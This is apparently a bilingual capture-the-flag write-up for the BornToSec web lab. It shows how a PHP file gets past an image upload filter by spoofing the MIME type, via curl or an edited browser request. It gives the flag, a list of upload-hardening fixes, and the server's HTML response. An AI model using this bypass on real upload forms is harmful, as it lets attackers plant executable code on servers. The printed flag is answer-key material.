First, we try to Upload a real .jpg image.
response: -> /tmp/pacific.jpg succesfully uploaded.

Observations:

- The server does not rename the file.
- The storage path is known: /tmp/.

Then, We test if the server checks file content.

- echo "<?php echo 'Toto42!'; ?>" > ./shell.php.jpg
  -> /tmp/shell.php.jpg succesfully uploaded.

Then, we attempt to access the file.

- http://localhost:8080/tmp/shell.php.jpg
  -> 404 Not found

Now, Using curl:

- curl "http://localhost:8080/tmp/shell.php.jpg"
  -> 404 Not Found

-- > Result, Nothing !

So, we try uploading a .php file directly.
-> -> Your image was not uploaded.

Then we will try to Force upload via curl by spoofing the MIME type.

- Modify the Content-Type header to trick the server into accepting the file as a JPEG.
- Run the following curl command (execute from the directory where shell.php is located):
- curl -X POST \
  -F "Upload=Upload" \
  -F "uploaded=@shell.php;type=image/jpeg" \
  "http://localhost:8080/index.php?page=upload"

And .... Tada ! (see the curl's response below)
-> The flag is : 46910d9ce35b385885a9f7e2b336249d622f29b267a1771fbacf52133beddba8

2nd Option:
We can also try uploading the file via the browser (-> "Your image was not uploaded") and then modify the request (Edit & Resend).
We need to ensure logs are preserved to see the outgoing request.

Do not modify the Content-Type in the header, but the one in the body:

Content-Disposition: form-data; name="uploaded"; filename="shell.php"
Content-Type: application/x-php

and replace:

- Content-Type: application/x-php
  by:
- Content-Type: image/jpeg

... Tada ... !
The flag is : 46910d9ce35b385885a9f7e2b336249d622f29b267a1771fbacf52133beddba8

-
- --> How to Patch or Prevent File Upload Vulnerabilities:

1. Validate File Extensions and Content
   Check both the file extension and the actual content (e.g., using file command or magic numbers).
   Reject files with mismatched extensions and content.

2. Rename Uploaded Files
   Assign random names to uploaded files to prevent path prediction.

3. Restrict File Permissions
   Store uploaded files outside the web root or in a non-executable directory.
   Set strict permissions (e.g., chmod 644).

4. Use Secure Upload Directories
   Store files in a directory not accessible via direct URL.
   Serve files via a script that enforces access control.

5. Implement MIME Type Validation
   Validate the Content-Type header and body against a whitelist of allowed types.
   Reject requests with spoofed MIME types.

6. Disable Remote Execution
   Ensure the server does not execute files in upload directories.
   Use .htaccess or server configuration to block execution.

7. Log and Monitor Uploads
   Log all upload attempts, including headers and file metadata.
   Alert on suspicious activity (e.g., repeated failed uploads).

8. Use CSRF Protection
   Implement CSRF tokens for upload forms to prevent unauthorized requests.

-

- - - - - - - - - - - - - - - - - - - - [ Fr ] - - - - - - - - - - - - - - - - - - - -

-

D'abord, essayer de télécharger une vraie image .jpg
-> /tmp/pacific.jpg succesfully uploaded.

On voit que le serveur ne:

- Ne renomme pas le fichier
- On connaît le chemin où celui-ci est stocké

On va créer un fichier pour voir si le serveur vérifie le contenu :

- echo "<?php echo 'Toto42!'; ?>" > ./shell.php.jpg
  -> /tmp/shell.php.jpg succesfully uploaded.

On va tenter d'y accéder :

- http://localhost:8080/tmp/shell.php.jpg
  -> 404 Not found

On retente avec un curl pour voir la réponse :

- curl "http://localhost:8080/tmp/shell.php.jpg"
  -> 404 Not Found

...

On va essayer de télécharger directement un fichier .php
-> Your image was not uploaded.

On va essayer de forcer le téléchargement via un curl en modifiant le MIME type et voir ce que ça donne,
pour cela, on va modifier le Content-type dans l'en-tête pour lui faire croire à un jpeg :
(Le curl est à faire à la racine où le fichier shell.php se trouve !)

- curl -X POST \
  -F "Upload=Upload" \
  -F "uploaded=@shell.php;type=image/jpeg" \
  "http://localhost:8080/index.php?page=upload"

Tada... !
--> The flag is : 46910d9ce35b385885a9f7e2b336249d622f29b267a1771fbacf52133beddba8

Option 2:
On peut aussi tenter, via le navigateur, de télécharger le fichier (→ "Your image was not uploaded"), puis de modifier la requête (Edit & Resend).
En modifiant le Content-Type (les logs doivent être conservés pour voir la requête partante) :

Il ne faut pas modifier le Content-Type du header, mais celui du body :
Content-Disposition: form-data; name="uploaded"; filename="shell.php"
Content-Type: application/x-php

et remplacer:

- Content-Type: application/x-php
  par:
- Content-Type: image/jpeg

... Tada ... !
--> The flag is : 46910d9ce35b385885a9f7e2b336249d622f29b267a1771fbacf52133beddba8

-
- --> Comment Corriger ou Éviter ces Vulnérabilités de Téléchargement de Fichiers

1. Valider les Extensions et le Contenu des Fichiers
   Vérifier à la fois l’extension et le contenu réel du fichier (ex. : avec la commande file ou les "magic numbers").
   Rejeter les fichiers dont l’extension et le contenu ne correspondent pas.

2. Renommer les Fichiers Téléchargés
   Attribuer des noms aléatoires aux fichiers téléchargés pour éviter la prédiction des chemins.

3. Restreindre les Permissions des Fichiers
   Stocker les fichiers téléchargés en dehors de la racine web ou dans un répertoire non exécutable.
   Définir des permissions strictes (ex. : chmod 644).

4. Utiliser des Répertoires de Téléchargement Sécurisés
   Stocker les fichiers dans un répertoire inaccessible via une URL directe.
   Servir les fichiers via un script qui applique un contrôle d’accès.

5. Valider le Type MIME
   Valider l’en-tête et le corps du Content-Type par rapport à une liste blanche des types autorisés.
   Rejeter les requêtes avec des types MIME falsifiés.

6. Désactiver l’Exécution à Distance
   S’assurer que le serveur n’exécute pas les fichiers dans les répertoires de téléchargement.
   Utiliser .htaccess ou la configuration du serveur pour bloquer l’exécution.

7. Journaliser et Surveiller les Téléchargements (Logs / Alertes)
   Journaliser toutes les tentatives de téléchargement, y compris les en-têtes et les métadonnées des fichiers.
   Alerter en cas d’activité suspecte (ex. : tentatives répétées de téléchargement échouées).

8. Utiliser une Protection CSRF
   Implémenter des jetons CSRF pour les formulaires de téléchargement afin d’éviter les requêtes non autorisées.

-

- - - - - - - - - - - - - - - - - - - - [ Response ] - - - - - - - - - - - - - - - - - - - -

-

<!DOCTYPE HTML>
<html>
        <head>
                <title>BornToSec - Web Section</title>
                <meta http-equiv="content-type" content="text/html; charset=utf-8" />
                <meta name="description" content="" />
                <meta name="keywords" content="" />
                <!--[if lte IE 8]><script src="js/html5shiv.js"></script><![endif]-->
                <script src="js/jquery.min.js"></script>
                <script src="js/skel.min.js"></script>
                <script src="js/skel-layers.min.js"></script>
                <script src="js/init.js"></script>
                <noscript>
                        <link rel="shortcut icon" type="image/x-icon" href="/favicon.ico" />
                        <link rel="icon" type="image/x-icon" href="favicon.ico" />
                        <link rel="stylesheet" href="css/skel.css" />
                        <link rel="stylesheet" href="css/style.css" />
                        <link rel="stylesheet" href="css/style-xlarge.css" />
                </noscript>
        </head>
        <body class="landing">
                <!-- Header -->
                <header id="header" >
                                                                <a href=http://10.0.2.15><img src=http://10.0.2.15/images/42.jpeg height=82px width=82px/></a>
                                                                <nav id="nav">
                                        <ul>
                                                <li><a href="index.php">Home</a></li>
                                                <li><a href="?page=survey">Survey</a></li>
                                                <li><a href="?page=member">Members</a></li>
                                        </ul>
                                </nav>
                        </header>

                <!-- Main -->
                        <section id="main" class="wrapper">
                                <div class="container" style="margin-top:75px">

<pre><center><h2 style="margin-top:50px;">The flag is : 46910d9ce35b385885a9f7e2b336249d622f29b267a1771fbacf52133beddba8</h2><br/><img src="images/win.png" alt="" width=200px height=200px></center> </pre><pre>/tmp/shell.php succesfully uploaded.</pre>
<table width=50%>
        <tr style="background-color:transparent;border:none;"><td colspan=2><h2 align=center>File upload:</h2></td></tr>

        <tr style="background-color:transparent;border:none;">
                                <td align=center style="vertical-align:middle;">
                        <img src="images/upload.png" width=150px/>
                </td>
                <td>

<form enctype="multipart/form-data" action="#" method="POST">

        <input type="hidden" name="MAX_FILE_SIZE" value="100000" />
        Choose an image to upload:
        <br />
        <input name="uploaded" type="file" /><br />
        <br />
        <input type="submit" name="Upload" value="Upload">

        </form>

                </td>
        </tr>

</table>
                                </div>
                        </section>
                <!-- Footer -->
                        <footer id="footer">
                                <div class="container">
                                        <ul class="icons">
                                                <li><a href="index.php?page=redirect&site=facebook" class="icon fa-facebook"></a></li>
                                                <li><a href="index.php?page=redirect&site=twitter" class="icon fa-twitter"></a></li>
                                                <li><a href="index.php?page=redirect&site=instagram" class="icon fa-instagram"></a></li>
                                        </ul>
                                        <ul class="copyright">
                                                <a href="?page=b7e44c7a40c5f80139f0a50f3650fb2bd8d00b0d24667c4c2ca32c88e13b758f"><li>&copy; BornToSec</li></a>
                                        </ul>
                                </div>
                        </footer>
        </body>
</html>
